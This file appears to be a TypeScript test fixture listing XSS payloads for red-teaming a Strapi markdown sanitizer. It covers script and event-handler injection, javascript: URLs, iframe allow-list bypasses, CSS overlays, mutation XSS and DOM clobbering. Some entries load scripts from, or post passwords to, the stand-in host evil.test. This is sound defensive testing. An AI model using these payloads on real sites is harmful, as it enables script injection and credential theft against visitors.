// Red-team payload corpus for the Strapi-markdown sanitizer
// (src/lib/markdown.ts). Each entry is [name, markdown/HTML an attacker with
// CMS author access could save into a body field]. Every payload that can
// run script calls `alert(1)`, so "did anything execute" is a single check.
//
// Used by tests/unit/markdown-redteam.test.ts. Add new vectors here.

export const PAYLOADS: ReadonlyArray<readonly [name: string, payload: string]> = [
  // ── Script execution ────────────────────────────────────────────────────
  ['script tag', '<script>alert(1)</script>'],
  ['script after markdown', 'hello\n\n<script src="https://evil.test/x.js"></script>'],
  ['img onerror', '<img src=x onerror=alert(1)>'],
  ['svg onload', '<svg onload=alert(1)><circle r=1 /></svg>'],
  ['svg script', '<svg><script>alert(1)</script></svg>'],
  ['svg animate href', '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a></svg>'],
  ['svg use data', '<svg><use href="data:image/svg+xml,<svg id=x xmlns=http://www.w3.org/2000/svg><script>alert(1)</script></svg>#x"/></svg>'],
  ['svg xlink href', '<svg><a xlink:href="javascript:alert(1)"><text y="10">x</text></a></svg>'],
  ['details ontoggle', '<details open ontoggle=alert(1)>x</details>'],
  ['video source onerror', '<video><source onerror="alert(1)"></video>'],
  ['audio onerror', '<audio src=x onerror=alert(1)>'],
  ['input autofocus onfocus', '<input autofocus onfocus=alert(1)>'],
  ['marquee onstart', '<marquee onstart=alert(1)>x</marquee>'],
  ['null byte in tag', '<scr\u0000ipt>alert(1)</scr\u0000ipt>'],
  ['comment trick', '<!--><script>alert(1)</script>-->'],
  ['cdata', '<![CDATA[<script>alert(1)</script>]]>'],

  // ── Dangerous URL schemes ───────────────────────────────────────────────
  ['md link javascript', '[click](javascript:alert(1))'],
  ['md link entity-encoded javascript', '[click](&#106;avascript:alert(1))'],
  ['md image javascript', '![x](javascript:alert(1))'],
  ['md autolink javascript', '<javascript:alert(1)>'],
  ['html a javascript', '<a href="javascript:alert(1)">x</a>'],
  ['html a javascript with tab', '<a href="java&#9;script:alert(1)">x</a>'],
  ['html a javascript with U+2028', '<a href="javascript\u2028:alert(1)">x</a>'],
  ['html a data html', '<a href="data:text/html,<script>alert(1)</script>">x</a>'],
  ['html a vbscript', '<a href="vbscript:msgbox(1)">x</a>'],
  ['img srcset javascript', '<img srcset="javascript:alert(1) 1x">'],
  ['nested markdown in html block', '<div>\n\n[x](javascript:alert(1))\n\n</div>'],

  // ── markdown-it-attrs: authors can attach arbitrary attributes ──────────
  ['attrs onclick on link', '[link](https://example.com){onclick=alert(1)}'],
  ['attrs onmouseover on paragraph', 'hello {onmouseover=alert(1)}'],
  ['attrs href javascript', '[x](https://a.test){href=javascript:alert(1)}'],
  ['attrs srcdoc', 'text {srcdoc="<script>alert(1)</script>"}'],
  ['attrs heading id breakout', '# x {#"><script>alert(1)</script>}'],

  // ── iframe allow-list (ArcGIS only) ─────────────────────────────────────
  ['iframe other host', '<iframe src="https://evil.test/"></iframe>'],
  ['iframe javascript', '<iframe src="javascript:alert(1)"></iframe>'],
  ['iframe data', '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>'],
  ['iframe srcdoc only', '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
  ['iframe srcdoc beside allowed src', '<iframe src="https://storymaps.arcgis.com/x" srcdoc="<script>alert(1)</script>"></iframe>'],
  ['iframe onload beside allowed src', '<iframe src="https://storymaps.arcgis.com/x" onload="alert(1)"></iframe>'],
  ['iframe lookalike suffix', '<iframe src="https://arcgis.com.evil.test/x"></iframe>'],
  ['iframe lookalike prefix', '<iframe src="https://evilarcgis.com/x"></iframe>'],
  ['iframe userinfo', '<iframe src="https://arcgis.com@evil.test/x"></iframe>'],
  ['iframe userinfo with password', '<iframe src="https://storymaps.arcgis.com:pw@evil.test/x"></iframe>'],
  ['iframe backslash userinfo', '<iframe src="https://evil.test\\@arcgis.com/x"></iframe>'],
  ['iframe backslash host', '<iframe src="https://arcgis.com\\.evil.test/x"></iframe>'],
  ['iframe plain http', '<iframe src="http://storymaps.arcgis.com/x"></iframe>'],
  ['iframe protocol-relative', '<iframe src="//evil.test/arcgis.com/"></iframe>'],
  ['iframe leading whitespace', '<iframe src=" https://evil.test/#https://arcgis.com/"></iframe>'],
  ['iframe newline', '<iframe src="https://evil.test/\nhttps://arcgis.com/"></iframe>'],

  // ── Elements that should never survive ──────────────────────────────────
  ['object', '<object data="https://evil.test/x.swf"></object>'],
  ['embed', '<embed src="https://evil.test/x">'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.test/">'],
  ['base href', '<base href="https://evil.test/">'],
  ['link stylesheet', '<link rel="stylesheet" href="https://evil.test/x.css">'],
  ['style tag', '<style>body{background:url(https://evil.test/t)} a{position:fixed;inset:0}</style>'],
  ['isindex', '<isindex action="javascript:alert(1)" type=image>'],

  // ── Phishing / UI redress without script ────────────────────────────────
  ['credential form', '<form action="https://evil.test/steal"><input name="password" type="password"><button>Sign in</button></form>'],
  ['button formaction', '<form><button formaction="javascript:alert(1)">x</button></form>'],
  ['full-page overlay link', '<a href="https://evil.test" style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999">x</a>'],
  ['style url javascript', '<div style="background:url(javascript:alert(1))">x</div>'],
  ['attrs style overlay', 'para {style="position:fixed;inset:0"}'],
  // The same overlay, written so that a regex over the raw attribute text
  // does not see the word "position" followed by a colon.
  ['overlay via CSS comment', '<a href="https://evil.test" style="position/**/:/**/fixed;inset:0">x</a>'],
  ['overlay via CSS escape', '<a href="https://evil.test" style="\\70osition:fixed;top:0;left:0;width:100%;height:100%">x</a>'],
  ['overlay via transform and z-index', '<a href="https://evil.test" style="transform:translate(-50%,-50%) scale(99);z-index:9999">x</a>'],
  ['overlay on MathML and SVG', '<math style="position:fixed;inset:0"><mtext>x</mtext></math><svg style="position:fixed;inset:0"><text>x</text></svg>'],
  ['style background url beacon', '<p style="background:url(https://evil.test/beacon)">x</p>'],

  // ── Mutation XSS ────────────────────────────────────────────────────────
  ['mxss noscript', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">'],
  ['mxss math mglyph', '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">'],
  ['mxss svg style', '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'],
  ['mxss nested form', '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>'],
  ['mxss template', '<template><script>alert(1)</script></template>'],
  ['mxss select template', '<select><template><style><!--</style><a rel="--></style></template></select><img id=x src onerror=alert(1)>">'],

  // ── DOM clobbering ──────────────────────────────────────────────────────
  ['dom clobbering', '<img name="body"><form id="defaultView"><input name="cookie">'],
  ['attrs id/name clobbering', 'text {#getElementById name=cookie}'],
  ['iframe name clobbering', '<iframe src="https://storymaps.arcgis.com/x" name="location"></iframe>'],
];
